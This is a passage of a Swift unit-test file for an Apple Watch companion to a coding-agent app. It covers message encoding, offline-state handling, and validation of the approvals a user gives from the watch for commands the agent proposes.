        let decodedReq = try XCTUnwrap(WatchConnectivityCodec.decodeVoiceAudioRequestPayload(reqPayload))
        XCTAssertEqual(decodedReq, audioReq)

        let response = WatchVoiceTranscriptResponse(
            sessionId: "voice-sess-1",
            committedText: "允许执行",
            partialText: "",
            isFinal: true,
            detectedApprovalIntent: .approve
        )
        let resPayload = try XCTUnwrap(WatchConnectivityCodec.encodeVoiceTranscriptResponsePayload(response))
        let decodedRes = try XCTUnwrap(WatchConnectivityCodec.decodeVoiceTranscriptResponsePayload(resPayload))
        XCTAssertEqual(decodedRes, response)

        // Command with approvalScope & confirmedByVoice round-trips
        let alwaysCmd = WatchRemoteCommand(
            kind: .approveCommand,
            cascadeId: WatchVerificationFixtures.rateLimiterCascadeId,
            stepIndex: 4,
            approvalScope: .always,
            confirmedByVoice: true,
            wristVerified: true
        )
        let cmdPayload = try XCTUnwrap(WatchConnectivityCodec.encodeCommandPayload(alwaysCmd))
        let decodedCmd = try XCTUnwrap(WatchConnectivityCodec.decodeCommandPayload(cmdPayload))
        XCTAssertEqual(decodedCmd.approvalScope, .always)
        XCTAssertTrue(decodedCmd.confirmedByVoice)
        XCTAssertTrue(decodedCmd.wristVerified)

        // Resilient enum decoding for new v1.2 wire enums
        XCTAssertEqual(try JSONDecoder().decode(WatchVoiceSessionPhase.self, from: Data(#""futureOrbV9""#.utf8)), .idle)
        XCTAssertEqual(try JSONDecoder().decode(WatchVoiceCapturePurpose.self, from: Data(#""futurePurpose""#.utf8)), .dictatePrompt)
        XCTAssertEqual(try JSONDecoder().decode(WatchVoiceApprovalIntent.self, from: Data(#""maybe""#.utf8)), .none)
        XCTAssertEqual(try JSONDecoder().decode(WatchApprovalRiskLevel.self, from: Data(#""criticalV9""#.utf8)), .standard)
        XCTAssertEqual(try JSONDecoder().decode(WatchApprovalGrantScope.self, from: Data(#""foreverV9""#.utf8)), .once)

        // Complication snapshot store round-trip
        let snap = WatchVerificationFixtures.makeSnapshot(for: .sessions)
        WatchComplicationSnapshotStore.save(snap)
        let loaded = WatchComplicationSnapshotStore.load()
        XCTAssertEqual(loaded?.activeDeviceName, "MacBook Pro")
        XCTAssertEqual(loaded?.sessions.count, 3)

    }

    @MainActor
    func testWatchAndIosStatusReconciliationIgnoreZombieStepsAndPreserveCanonicalOrder() {
        let now = Date()
        let ninetyFourMinAgo = now.addingTimeInterval(-5653)
        let twoMinAgo = now.addingTimeInterval(-120)
        let cid = "cas-watch-zombie-order"

        let store = AntigravitySessionStore.makeLiveStore()
        let demoHost = RemoteHostInstance(
            instanceId: "demo-mac-1",
            hostname: "Demo MacBook",
            version: "2.36.0",
            channel: .cloudRelay,
            endpointURL: URL(string: "https://antigravity.google.com/r/demo-mac-1")!,
            isOnline: true,
            latencyMs: 28
        )
        store.hosts = [demoHost]
        store.activeHost = demoHost
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        store.summaries = [
            CascadeSummary(
                cascadeId: cid,
                title: "Keyboard fix",
                projectSlug: "demo",
                workspaceUri: "file:///Users/dev/demo",
                branchName: "main",
                status: .unspecified, // CASCADE_RUN_STATUS_IDLE
                stepCount: 16,
                currentStepIndex: 16,
                totalSteps: 16,
                updatedAt: twoMinAgo,
                statusSubtitle: "Idle · 16 steps"
            )
        ]
        // Out-of-order steps + a 94-minute-old zombie IN_PROGRESS thinking step + 14 trailing tool steps
        var steps: [CascadeStep] = [
            CascadeStep(
                cascadeId: cid,
                stepIndex: 2,
                type: .notifyUser,
                status: .done,
                createdAt: twoMinAgo,
                plannerResponse: PlannerResponsePayload(response: "CI passed and PR is ready.")
            ),
            CascadeStep(
                cascadeId: cid,
                stepIndex: 0,
                type: .userInput,
                status: .done,
                createdAt: ninetyFourMinAgo,
                userInput: "Fix home keyboard avoidance"
            ),
            CascadeStep(
                cascadeId: cid,
                stepIndex: 1,
                type: .plannerResponse,
                status: .inProgress,
                createdAt: ninetyFourMinAgo,
                plannerResponse: PlannerResponsePayload(response: "", thinking: "Old reasoning")
            )
        ]
        for idx in 3...15 {
            steps.append(
                CascadeStep(
                    cascadeId: cid,
                    stepIndex: idx,
                    type: .generic,
                    status: idx == 15 ? .inProgress : .done,
                    createdAt: ninetyFourMinAgo,
                    fallbackSummary: "Historical tool \(idx)"
                )
            )
        }
        store.activeCascadeId = cid
        store.stepsByCascadeId[cid] = steps

        // 1. iOS reconciliation & isCascadeStreaming must NOT flip idle summary back to running
        let reconciled = AntigravitySessionStore.reconcileSummaryStreamingStatus(
            currentStatus: .unspecified,
            remoteSteps: CascadeStep.canonicalizeSteps(steps),
            withinOptimisticSendWindow: false,
            now: now
        )
        XCTAssertEqual(reconciled.status, .unspecified)
        XCTAssertFalse(reconciled.stillActive)
        XCTAssertFalse(store.isCascadeStreaming)

        // 2. Sparse mid-history merge must NOT truncate trailing steps
        let canonical = CascadeStep.canonicalizeSteps(steps)
        let sparseUpdate = [
            CascadeStep(
                cascadeId: cid,
                stepIndex: 5,
                type: .generic,
                status: .done,
                createdAt: ninetyFourMinAgo,
                fallbackSummary: "Updated tool 5"
            )
        ]
        let merged = AntigravitySessionStore.mergeIncomingStepsPreservingCachedPrefix(
            existing: canonical,
            incoming: sparseUpdate,
            totalLengthHint: 16,
            isSnapshotComplete: false
        )
        XCTAssertEqual(merged.count, 16)
        XCTAssertEqual(merged.map(\.stepIndex), Array(0...15))
        XCTAssertEqual(merged[5].fallbackSummary, "Updated tool 5")

        // 3. Watch projection must keep idle status, sort messages canonically, include notifyUser, and survive >12 trailing tools
        let snapshot = WatchCompanionProjector.project(from: store)
        let watchSession = snapshot.sessions.first(where: { $0.cascadeId == cid })
        XCTAssertNotNil(watchSession)
        XCTAssertEqual(watchSession?.status, .idle)
        XCTAssertEqual(watchSession?.recentMessages.map(\.text), [
            "Fix home keyboard avoidance",
            "CI passed and PR is ready."
        ])
    }

    // MARK: - Watch Offline States (`v2-ds-watch-offline`): Link State, Approval Guards, Queued Messages

    func testWatchLinkStatePriorityAndHumanCopy() {
        // 1. Phone unreachable wins even if cached snapshot claims phone & host were online
        let unreachable = WatchLinkState.resolve(
            isPhoneReachable: false,
            phoneOnline: true,
            hostOnline: true,
            hostName: "MacBook Pro"
        )
        XCTAssertEqual(unreachable, .phoneUnreachable)
        XCTAssertEqual(unreachable.shortWords(.english), PocketIonWords.noIPhone(.english))
        XCTAssertEqual(unreachable.topChipSymbolName, "iphone.slash")
        XCTAssertEqual(unreachable.blockedWords(.english), "Needs iPhone to approve")
        XCTAssertEqual(unreachable.queuedReason(.english), "for iPhone")
        XCTAssertTrue(unreachable.isBlockedForApproval)

        // 2. Phone reachable but no internet -> phoneNoNetwork (never mislabelled as MacBook offline)
        let noNetwork = WatchLinkState.resolve(
            isPhoneReachable: true,
            phoneOnline: false,
            hostOnline: false,
            hostName: "MacBook Pro"
        )
        XCTAssertEqual(noNetwork, .phoneNoNetwork)
        XCTAssertEqual(noNetwork.shortWords(.english), PocketIonWords.noNetwork(.english))
        XCTAssertEqual(noNetwork.topChipSymbolName, "wifi.slash")
        XCTAssertEqual(noNetwork.blockedWords(.english), "iPhone has no network")
        XCTAssertEqual(noNetwork.queuedReason(.english), PocketIonWords.noNetwork(.english))
        XCTAssertTrue(noNetwork.isBlockedForApproval)

        // 3. Phone reachable & online, host offline -> hostOffline
        let hostDown = WatchLinkState.resolve(
            isPhoneReachable: true,
            phoneOnline: true,
            hostOnline: false,
            hostName: "MacBook Pro"
        )
        XCTAssertEqual(hostDown, .hostOffline(hostName: "MacBook Pro"))
        XCTAssertNil(hostDown.shortWords(.english))
        XCTAssertEqual(hostDown.blockedWords(.english), "MacBook Pro is offline")
        XCTAssertEqual(hostDown.queuedReason(.english), "MacBook Pro offline")
        XCTAssertTrue(hostDown.isBlockedForApproval)

        // 4. All links up -> ok
        let ok = WatchLinkState.resolve(
            isPhoneReachable: true,
            phoneOnline: true,
            hostOnline: true,
            hostName: "MacBook Pro"
        )
        XCTAssertEqual(ok, .ok)
        XCTAssertFalse(ok.isBlockedForApproval)
        XCTAssertNil(ok.blockedWords(.english))
    }

    func testWatchSnapshotOfflineFieldsRoundTripAndLegacyDecodeDefaults() throws {
        // Legacy snapshot JSON without phoneOnline / queuedMessageStatuses / hostOnline / deliveryState decodes cleanly
        let legacyJson = Data("""
        {
          "version": 1,
          "generatedAt": "2026-06-01T12:00:00Z",
          "activeDeviceId": "mac-1",
          "activeDeviceName": "MacBook Pro",
          "activeDeviceKind": "laptop",
          "activeDeviceOnline": true,
          "devices": [],
          "sessions": [
            {
              "cascadeId": "cas-1",
              "title": "Demo",
              "status": "running",
              "recentMessages": [
                { "id": "m1", "isUser": true, "text": "hello" }
              ]
            }
          ]
        }
        """.utf8)
        let decodedLegacy = try XCTUnwrap(WatchConnectivityCodec.decodeSnapshot(from: legacyJson))
        XCTAssertTrue(decodedLegacy.phoneOnline)
        XCTAssertTrue(decodedLegacy.queuedMessageStatuses.isEmpty)
        XCTAssertNil(decodedLegacy.sessions.first?.hostOnline)
        XCTAssertNil(decodedLegacy.sessions.first?.recentMessages.first?.deliveryState)

        // New fields round-trip and participate in contentEquals
        var snapA = WatchVerificationFixtures.makeSnapshot(for: .sessions)
        snapA.phoneOnline = false
        snapA.queuedMessageStatuses = [
            WatchQueuedMessageStatus(commandId: "cmd-1", cascadeId: "cas-1", state: .queued)
        ]
        var snapB = snapA
        XCTAssertTrue(snapA.contentEquals(snapB))
        snapB.phoneOnline = true
        XCTAssertFalse(snapA.contentEquals(snapB))

        let encoded = try XCTUnwrap(WatchConnectivityCodec.encodeSnapshot(snapA))
        let decoded = try XCTUnwrap(WatchConnectivityCodec.decodeSnapshot(from: encoded))
        XCTAssertFalse(decoded.phoneOnline)
        XCTAssertEqual(decoded.queuedMessageStatuses.first?.commandId, "cmd-1")
        XCTAssertEqual(decoded.queuedMessageStatuses.first?.state, .queued)

        // CommandAck payload round-trip + legacy ack compatibility
        let ack = WatchCommandAck(accepted: false, reason: "iPhone has no network", updatedSnapshot: snapA)
        let ackPayload = WatchConnectivityCodec.encodeCommandAckPayload(ack)
        let decodedAck = WatchConnectivityCodec.decodeCommandAckPayload(ackPayload)
        XCTAssertFalse(decodedAck.accepted)
        XCTAssertEqual(decodedAck.reason, "iPhone has no network")
        XCTAssertEqual(decodedAck.updatedSnapshot?.phoneOnline, false)

        let legacyAck = WatchConnectivityCodec.decodeCommandAckPayload(["ack": true])
        XCTAssertTrue(legacyAck.accepted)
        XCTAssertNil(legacyAck.reason)

        // Resilient enum decoding for WatchQueuedDeliveryState
        let unknownDelivery = try JSONDecoder().decode(WatchQueuedDeliveryState.self, from: Data(#""futureDeliveryV9""#.utf8))
        XCTAssertEqual(unknownDelivery, .queued)
    }

    @MainActor
    func testWatchProjectorDistinguishesPhoneNoNetworkFromHostOfflineAndProjectsOutboxState() {
        let store = AntigravitySessionStore.makeLiveStore()
        let macHost = RemoteHostInstance(
            instanceId: "mac-1",
            hostname: "MacBook Pro",
            version: "2.42.0",
            channel: .cloudRelay,
            endpointURL: URL(string: "https://antigravity.google.com/r/mac-1")!,
            isOnline: false,
            latencyMs: 0
        )
        store.hosts = [macHost]
        store.activeHost = macHost
        store.hasPairedBackend = true
        store.isLiveBackendConnected = false
        store.isCloudOnline = true
        store.isCloudReauthRequired = false
        store.isDeviceNetworkReachable = true
        store.availableRelayInstances = [
            RelayInstanceInfo(uuid: "mac-1", name: "MacBook Pro", status: .disconnected)
        ]
        store.summaries = [
            CascadeSummary(
                cascadeId: "cas-local",
                title: "Add rate limiter",
                projectSlug: "svc",
                workspaceUri: "file:///Users/dev/svc",
                branchName: "main",
                status: .waiting,
                stepCount: 4,
                currentStepIndex: 4,
                totalSteps: 7,
                isCloud: false,
                originInstanceUuid: "mac-1",
                originHostName: "MacBook Pro"
            ),
            CascadeSummary(
                cascadeId: "cas-cloud",
                title: "Dark mode settings",
                projectSlug: "ui",
                workspaceUri: "file:///Users/dev/ui",
                branchName: "main",
                status: .inProgress,
                stepCount: 2,
                currentStepIndex: 2,
                totalSteps: 5,
                isCloud: true
            )
        ]
        store.stepsByCascadeId["cas-cloud"] = [
            CascadeStep(
                cascadeId: "cas-cloud",
                stepIndex: 0,
                type: .userInput,
                status: .pending,
                userInput: "Use the system accent color",
                isQueuedInOutbox: true
            )
        ]

        // Case 1: Phone has internet, MacBook offline, Cloud online -> local session hostOnline=false, cloud session hostOnline=true
        let hostOfflineSnap = WatchCompanionProjector.project(from: store)
        XCTAssertTrue(hostOfflineSnap.phoneOnline)
        let localSession = hostOfflineSnap.sessions.first(where: { $0.cascadeId == "cas-local" })
        let cloudSession = hostOfflineSnap.sessions.first(where: { $0.cascadeId == "cas-cloud" })
        XCTAssertEqual(localSession?.isHostOnline(in: hostOfflineSnap), false)
        XCTAssertEqual(cloudSession?.isHostOnline(in: hostOfflineSnap), true)
        XCTAssertEqual(cloudSession?.recentMessages.first?.deliveryState, .queued)

        // Case 2: Phone loses internet -> phoneOnline=false, both MacBook and Cloud become unreachable
        store.isDeviceNetworkReachable = false
        let noNetSnap = WatchCompanionProjector.project(from: store)
        XCTAssertFalse(noNetSnap.phoneOnline)
        XCTAssertEqual(noNetSnap.sessions.first(where: { $0.cascadeId == "cas-local" })?.isHostOnline(in: noNetSnap), false)
        XCTAssertEqual(noNetSnap.sessions.first(where: { $0.cascadeId == "cas-cloud" })?.isHostOnline(in: noNetSnap), false)
        XCTAssertEqual(noNetSnap.sessions.first(where: { $0.cascadeId == "cas-cloud" })?.recentMessages.first?.queuedReason, "No network")
    }

    @MainActor
    func testWatchApprovalCommandValidatorEnforcesLivePathFreshnessAndPendingStep() {
        let now = Date()
        let store = AntigravitySessionStore.makeLiveStore()
        let macHost = RemoteHostInstance(
            instanceId: "mac-1",
            hostname: "MacBook Pro",
            version: "2.42.0",
            channel: .cloudRelay,
            endpointURL: URL(string: "https://antigravity.google.com/r/mac-1")!,
            isOnline: true,
            latencyMs: 22
        )
        store.hosts = [macHost]
        store.activeHost = macHost
        store.hasPairedBackend = true
        store.isLiveBackendConnected = true
        store.isDeviceNetworkReachable = true
        store.availableRelayInstances = [
            RelayInstanceInfo(uuid: "mac-1", name: "MacBook Pro", status: .connected)
        ]
        let cid = "cas-approve-guard"
        store.activeCascadeId = cid
        store.summaries = [
            CascadeSummary(
                cascadeId: cid,
                title: "Rate limiter",
                projectSlug: "svc",
                workspaceUri: "file:///Users/dev/svc",
                branchName: "main",
                status: .waiting,
                stepCount: 5,
                currentStepIndex: 5,
                totalSteps: 7,
                isCloud: false,
                originInstanceUuid: "mac-1",
                originHostName: "MacBook Pro"
            )
        ]
        store.stepsByCascadeId[cid] = [
            CascadeStep(
                cascadeId: cid,
                stepIndex: 5,
                type: .runCommand,
                status: .waiting,
                runCommand: RunCommandPayload(commandId: "cmd-5", commandLine: "vegeta attack -rate=2000/s", cwd: "/Users/dev/svc")
            )
        ]

        let validCmd = WatchRemoteCommand(
            kind: .approveCommand,
            cascadeId: cid,
            stepIndex: 5,
            wristVerified: true,
            createdAt: now.addingTimeInterval(-5)
        )
        XCTAssertTrue(WatchApprovalCommandValidator.validate(validCmd, in: store, deliveredViaQueuedTransfer: false, now: now).isAllowed)

        // 1. Delivered via queued transferUserInfo -> rejected
        let fromQueue = WatchApprovalCommandValidator.validate(validCmd, in: store, deliveredViaQueuedTransfer: true, now: now)
        XCTAssertFalse(fromQueue.isAllowed)

        // 2. Older than 30s -> rejected
        let staleCmd = WatchRemoteCommand(
            kind: .approveCommand,
            cascadeId: cid,
            stepIndex: 5,
            wristVerified: true,
            createdAt: now.addingTimeInterval(-45)
        )
        XCTAssertTrue(staleCmd.isApprovalExpired(now: now))
        XCTAssertFalse(WatchApprovalCommandValidator.validate(staleCmd, in: store, deliveredViaQueuedTransfer: false, now: now).isAllowed)

        // 3. Mismatched stepIndex (already resolved or moved on) -> rejected
        let wrongStep = WatchRemoteCommand(
            kind: .approveCommand,
            cascadeId: cid,
            stepIndex: 4,
            wristVerified: true,
            createdAt: now
        )
        XCTAssertFalse(WatchApprovalCommandValidator.validate(wrongStep, in: store, deliveredViaQueuedTransfer: false, now: now).isAllowed)

        // 4. iPhone has no network -> rejected with honest message
        store.isDeviceNetworkReachable = false
        let noNet = WatchApprovalCommandValidator.validate(validCmd, in: store, deliveredViaQueuedTransfer: false, now: now)
        XCTAssertFalse(noNet.isAllowed)
        XCTAssertEqual(noNet.refusal, .phoneOffline)

        // 5. Host offline while phone online -> rejected with host name
        store.isDeviceNetworkReachable = true
        store.isLiveBackendConnected = false
        store.availableRelayInstances = [
            RelayInstanceInfo(uuid: "mac-1", name: "MacBook Pro", status: .disconnected)
        ]
        let hostOff = WatchApprovalCommandValidator.validate(validCmd, in: store, deliveredViaQueuedTransfer: false, now: now)
        XCTAssertFalse(hostOff.isAllowed)
        XCTAssertEqual(hostOff.refusal, .offline(name: "MacBook Pro"))

        // 6. Command classification check
        XCTAssertTrue(WatchRemoteCommandKind.approveCommand.requiresLivePathOnly)
        XCTAssertTrue(WatchRemoteCommandKind.denyCommand.requiresLivePathOnly)
        XCTAssertTrue(WatchRemoteCommandKind.proceedPlan.requiresLivePathOnly)
        XCTAssertTrue(WatchRemoteCommandKind.acceptAllChanges.requiresLivePathOnly)
        XCTAssertFalse(WatchRemoteCommandKind.sendVoiceReply.requiresLivePathOnly)
        XCTAssertTrue(WatchRemoteCommandKind.sendVoiceReply.allowsOfflineQueueing)
        XCTAssertTrue(WatchRemoteCommandKind.createVoiceTask.allowsOfflineQueueing)
    }

    func testEmptyAwaitingSyncDoesNotFalseAlarmNoNetworkWhenPhoneIsReachable() {
        let empty = WatchCompanionSnapshot.emptyAwaitingSync
        XCTAssertTrue(empty.phoneOnline, "Before first iPhone snapshot arrives, Watch must not claim iPhone has no network")
        let link = WatchLinkState.resolve(
            isPhoneReachable: true,
            phoneOnline: empty.phoneOnline,
            hostOnline: empty.activeDeviceOnline,
            hostName: empty.activeDeviceName
        )
        XCTAssertNotEqual(link, .phoneNoNetwork)
        XCTAssertNil(link.shortWords(.english))
    }

    func testCompactSnapshotForWireStaysBelowWCSessionLimitForLargeMultibyteSessions() throws {
        let longChinese = String(repeating: "同步校验手表消息载荷上限测试文本", count: 12) // ~576 UTF-8 bytes each
        let titlePrefix = String(longChinese.prefix(32))
        let subtitlePrefix = String(longChinese.prefix(80))
        let bulletPrefix = String(longChinese.prefix(90))
        var sessions: [WatchSessionSnapshot] = []
        for idx in 0..<12 {
            var bubbles: [WatchChatBubbleItem] = []
            for bIdx in 0..<8 {
                bubbles.append(
                    WatchChatBubbleItem(
                        id: "b-\(idx)-\(bIdx)",
                        isUser: bIdx % 2 == 0,
                        isVoiceInput: false,
                        text: "\(idx)-\(bIdx): \(longChinese)"
                    )
                )
            }
            var compactFiles: [WatchChangedFileItem] = []
            for fIdx in 0..<6 {
                compactFiles.append(
                    WatchChangedFileItem(
                        id: "f-\(idx)-\(fIdx)",
                        filePath: "apps/ios/Watch/State/File\(fIdx).swift",
                        summary: "Updated sync state \(fIdx)",
                        additions: 20,
                        deletions: 5
                    )
                )
            }
            let artifact = WatchArtifactSummarySnapshot(
                id: "art-\(idx)",
                title: "Plan \(idx)",
                headline: subtitlePrefix,
                artifactPath: "/brain/plan_\(idx).md",
                points: [
                    WatchArtifactPoint(index: 1, spans: [WatchStyledTextSpan(text: bulletPrefix)]),
                    WatchArtifactPoint(index: 2, spans: [WatchStyledTextSpan(text: bulletPrefix)])
                ],
                primaryAction: .proceed
            )
            let changes = WatchChangesSnapshot(
                totalFiles: 6,
                totalAdditions: 120,
                totalDeletions: 35,
                compactFiles: compactFiles,
                worthALookFiles: [],
                intentGroups: [],
                isGroupedMode: true
            )
            sessions.append(
                WatchSessionSnapshot(
                    cascadeId: "cas-cjk-\(idx)",
                    title: "任务 \(idx) · \(titlePrefix)",
                    status: idx == 0 ? .running : .idle,
                    isCloud: idx % 2 == 1,
                    currentStepIndex: 3,
                    totalSteps: 6,
                    statusSubtitle: "Running",
                    hostName: "MacBook Pro",
                    hostOnline: true,
                    recentMessages: bubbles,
                    artifactSummary: artifact,
                    changes: changes
                )
            )
        }

        let giant = WatchCompanionSnapshot(
            activeDeviceId: "mac-1",
            activeDeviceName: "MacBook Pro",
            activeDeviceKind: .laptop,
            activeDeviceOnline: true,
            phoneOnline: true,
            devices: [
                WatchDeviceSnapshot(id: "mac-1", name: "MacBook Pro", kind: .laptop, isOnline: true, runningCount: 1, isSelected: true),
                WatchDeviceSnapshot(id: "cloud", name: "Cloud", kind: .cloud, isOnline: true, runningCount: 0, isSelected: false)
            ],
            sessions: sessions
        )

        let rawData = try XCTUnwrap(WatchConnectivityCodec.encodeSnapshot(giant))
        XCTAssertGreaterThan(rawData.count, WatchConnectivityCodec.maxWirePayloadBytes, "Test fixture must exceed wire cap before compaction")

        let packed = try XCTUnwrap(WatchConnectivityCodec.compactSnapshotForWire(giant))
        XCTAssertLessThanOrEqual(packed.data.count, WatchConnectivityCodec.maxWirePayloadBytes)
        XCTAssertLessThan(packed.data.count, 65_536)

        let decoded = try XCTUnwrap(WatchConnectivityCodec.decodeSnapshot(from: packed.data))
        XCTAssertEqual(decoded.activeDeviceId, "mac-1")
        XCTAssertEqual(decoded.devices.count, 2)
        XCTAssertFalse(decoded.sessions.isEmpty)
        XCTAssertEqual(decoded.sessions.first?.cascadeId, "cas-cjk-0")
    }

    #if canImport(ObjectiveC)
    /// Regression test for the Swift 6 `_dispatch_assert_queue_fail` crash triggered when a `@MainActor`
    /// caller passes closures directly to an Objective-C `WCSession.sendMessage`-shaped API whose
    /// `replyHandler`/`errorHandler` blocks lack `NS_SWIFT_SENDABLE` and are invoked on a background
    /// concurrent `OperationQueue`.
    @MainActor
    func testNonisolatedObjCWatchCallbackWrapperSurvivesBackgroundConcurrentQueueDelivery() async {
        final class FakeObjCSession: NSObject, @unchecked Sendable {
            private let delegateQueue: OperationQueue = {
                let q = OperationQueue()
                q.name = "com.pocketion.test.wcsession.concurrent"
                q.maxConcurrentOperationCount = 2
                return q
            }()

            @objc func sendMessage(
                _ message: [String: Any],
                replyHandler: (([String: Any]) -> Void)?,
                errorHandler: ((any Error) -> Void)?
            ) {
                let shouldFail = (message["fail"] as? Bool) == true
                delegateQueue.addOperation {
                    if shouldFail {
                        let err = NSError(domain: "WCErrorDomain", code: 7018, userInfo: nil)
                        errorHandler?(err)
                    } else {
                        replyHandler?(["ok": true])
                    }
                }
            }

            nonisolated func sendMessageNonisolated(
                _ message: [String: Any],
                replyHandler: (@Sendable ([String: Any]) -> Void)? = nil,
                errorHandler: (@Sendable (any Error) -> Void)? = nil
            ) {
                let objcReply: (([String: Any]) -> Void)? = replyHandler.map { handler in
                    { reply in handler(reply) }
                }
                let objcError: ((any Error) -> Void)? = errorHandler.map { handler in
                    { error in handler(error) }
                }
                sendMessage(message, replyHandler: objcReply, errorHandler: objcError)
            }
        }

        let session = FakeObjCSession()

        // 1. Error path (WCErrorDomain:7018 on background concurrent queue)
        let capturedErrorCode: Int = await withCheckedContinuation { continuation in
            session.sendMessageNonisolated(
                ["fail": true],
                replyHandler: { _ in
                    continuation.resume(returning: 0)
                },
                errorHandler: { error in
                    continuation.resume(returning: (error as NSError).code)
                }
            )
        }
        XCTAssertEqual(capturedErrorCode, 7018)

        // 2. Reply path on background concurrent queue
        let replyOk: Bool = await withCheckedContinuation { continuation in
            session.sendMessageNonisolated(
                ["fail": false],
                replyHandler: { reply in
                    continuation.resume(returning: (reply["ok"] as? Bool) == true)
                },
                errorHandler: { _ in
                    continuation.resume(returning: false)
                }
            )
        }
        XCTAssertTrue(replyOk)
    }
    #endif

    // MARK: - Watch v4 PR 2: Whole-Command Approval Visibility (`isWholeCommand` & `hostName`)

    @MainActor
    func testWatchPendingApprovalIsWholeCommandProjectionLegacyDecodeAndNotificationRoundTrip() throws {
        func makeWaitingStore(step: CascadeStep?, pendingTitle: String? = nil) -> AntigravitySessionStore {
            let store = AntigravitySessionStore.makeLiveStore()
            let macHost = RemoteHostInstance(
                instanceId: "mac-whole-1",
                hostname: "MacBook Pro",
                version: "2.42.0",
                channel: .cloudRelay,
                endpointURL: URL(fileURLWithPath: "/tmp/mac-whole-1"),
                isOnline: true,
                latencyMs: 18
            )
            store.hosts = [macHost]
            store.activeHost = macHost
            store.hasPairedBackend = true
            store.isLiveBackendConnected = true
            store.isDeviceNetworkReachable = true
            store.availableRelayInstances = [
                RelayInstanceInfo(uuid: "mac-whole-1", name: "MacBook Pro", status: .connected)
            ]
            let cid = "cas-whole-cmd-test"
            store.activeCascadeId = cid
            store.summaries = [
                CascadeSummary(
                    cascadeId: cid,
                    title: "Rate limiter",
                    projectSlug: "svc",
                    workspaceUri: "/Users/dev/svc",
                    branchName: "main",
                    status: .waiting,
                    stepCount: 5,
                    currentStepIndex: 5,
                    totalSteps: 7,
                    pendingInteractionTitle: pendingTitle,
                    isCloud: false,
                    originInstanceUuid: "mac-whole-1",
                    originHostName: "MacBook Pro"
                )
            ]
            store.stepsByCascadeId[cid] = step.map { [$0] } ?? []
            return store
        }

        // 1a. Full proposedCommandLine -> isWholeCommand == true, canAllowOnWatch == true, hostName populated
        let proposedStep = CascadeStep(
            cascadeId: "cas-whole-cmd-test",
            stepIndex: 5,
            type: .runCommand,
            status: .waiting,
            runCommand: RunCommandPayload(
                commandId: "cmd-proposed",
                commandLine: "echo fallback",
                proposedCommandLine: "swift test --filter WatchCompanionTests",
                cwd: "/Users/dev/svc"
            )
        )
        let proposedApproval = try XCTUnwrap(WatchCompanionProjector.project(from: makeWaitingStore(step: proposedStep)).activeApproval)
        XCTAssertEqual(proposedApproval.commandLine, "swift test --filter WatchCompanionTests")
        XCTAssertEqual(proposedApproval.isWholeCommand, true)
        XCTAssertTrue(proposedApproval.canAllowOnWatch)
        XCTAssertEqual(proposedApproval.hostName, "MacBook Pro")

        // 1b. Full commandLine (when proposedCommandLine is nil) -> isWholeCommand == true
        let cmdLineStep = CascadeStep(
            cascadeId: "cas-whole-cmd-test",
            stepIndex: 5,
            type: .runCommand,
            status: .waiting,
            runCommand: RunCommandPayload(
                commandId: "cmd-line",
                commandLine: "vegeta attack -rate=2000/s -duration=30s",
                cwd: "/Users/dev/svc"
            )
        )
        let cmdLineApproval = try XCTUnwrap(WatchCompanionProjector.project(from: makeWaitingStore(step: cmdLineStep)).activeApproval)
        XCTAssertEqual(cmdLineApproval.commandLine, "vegeta attack -rate=2000/s -duration=30s")
        XCTAssertEqual(cmdLineApproval.isWholeCommand, true)
        XCTAssertTrue(cmdLineApproval.canAllowOnWatch)
        XCTAssertEqual(cmdLineApproval.hostName, "MacBook Pro")

        // 2. Question (askQuestion) -> no approval at all, so never an Allow
        let askStep = CascadeStep(
            cascadeId: "cas-whole-cmd-test",
            stepIndex: 5,
            type: .generic,
            status: .waiting,
            requestedInteraction: RequestedInteraction(
                kind: .askQuestion,
                askQuestion: AskQuestionInteractionSpec(question: "Use Redis or in-memory cache?", options: ["Redis", "Memory"])
            )
        )
        let asked = WatchCompanionProjector.project(from: makeWaitingStore(step: askStep))
        XCTAssertNil(asked.activeApproval)
        XCTAssertEqual(asked.sessions.first?.question?.text, "Use Redis or in-memory cache?")

        // 3a. Permission (permission) -> isWholeCommand == false
        let permStep = CascadeStep(
            cascadeId: "cas-whole-cmd-test",
            stepIndex: 5,
            type: .generic,
            status: .waiting,
            requestedInteraction: RequestedInteraction(
                kind: .permission,
                permission: PermissionInteractionSpec(action: "write_file", target: "/Users/dev/svc/config.yaml")
            )
        )
        let permApproval = try XCTUnwrap(WatchCompanionProjector.project(from: makeWaitingStore(step: permStep)).activeApproval)
        XCTAssertEqual(permApproval.isWholeCommand, false)
        XCTAssertFalse(permApproval.canAllowOnWatch)

        // 3b. File permission (filePermission) -> isWholeCommand == false
        let filePermStep = CascadeStep(
            cascadeId: "cas-whole-cmd-test",
            stepIndex: 5,
            type: .generic,
            status: .waiting,
            requestedInteraction: RequestedInteraction(
                kind: .filePermission,
                filePermission: FilePermissionInteractionSpec(absolutePathUri: "/Users/dev/svc/.env")
            )
        )
        let filePermApproval = try XCTUnwrap(WatchCompanionProjector.project(from: makeWaitingStore(step: filePermStep)).activeApproval)
        XCTAssertEqual(filePermApproval.isWholeCommand, false)
        XCTAssertFalse(filePermApproval.canAllowOnWatch)

        // 4. Tool name (mcpToolName) -> isWholeCommand == false
        let mcpStep = CascadeStep(
            cascadeId: "cas-whole-cmd-test",
            stepIndex: 5,
            type: .generic,
            status: .waiting,
            requestedInteraction: RequestedInteraction(
                kind: .mcp,
                mcpServerName: "github",
                mcpToolName: "create_pull_request"
            )
        )
        let mcpApproval = try XCTUnwrap(WatchCompanionProjector.project(from: makeWaitingStore(step: mcpStep)).activeApproval)
        XCTAssertEqual(mcpApproval.commandLine, "create_pull_request")
        XCTAssertEqual(mcpApproval.isWholeCommand, false)
        XCTAssertFalse(mcpApproval.canAllowOnWatch)

        // 5. No text fallback -> "Approve pending action", isWholeCommand == false
        let fallbackApproval = try XCTUnwrap(WatchCompanionProjector.project(from: makeWaitingStore(step: nil)).activeApproval)
        XCTAssertEqual(fallbackApproval.commandLine, "Approve pending action")
        XCTAssertEqual(fallbackApproval.isWholeCommand, false)
        XCTAssertFalse(fallbackApproval.canAllowOnWatch)

        // 6. Old JSON payload without isWholeCommand / hostName decodes nil and canAllowOnWatch == false
        let legacyJson = Data("""
        {
          "id": "legacy-approval",
          "cascadeId": "cas-1",
          "cascadeTitle": "Rate limiter",
          "stepIndex": 5,
          "totalSteps": 7,
          "promptTitle": "Run this command?",
          "commandLine": "swift test",
          "relativeTimeLabel": "now"
        }
        """.utf8)
        let decodedLegacy = try JSONDecoder().decode(WatchPendingApproval.self, from: legacyJson)
